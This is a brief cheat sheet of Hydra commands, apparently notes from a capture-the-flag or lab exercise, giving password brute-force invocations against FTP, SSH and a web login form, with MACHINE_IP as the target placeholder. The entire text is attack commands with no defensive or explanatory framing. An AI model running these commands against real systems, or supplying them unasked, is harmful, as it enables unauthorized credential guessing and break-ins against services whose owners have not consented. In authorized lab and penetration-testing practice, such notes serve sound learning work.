# Hydra
    hydra -l user -P passlist.txt ftp://MACHINE_IP
    hydra -l <username> -P <full path to pass> MACHINE_IP -t 4 ssh

## Post Web Form
    hydra -l <username> -P <wordlist> MACHINE_IP http-post-form "/:username=^USER^&password=^PASS^:F=incorrect" -V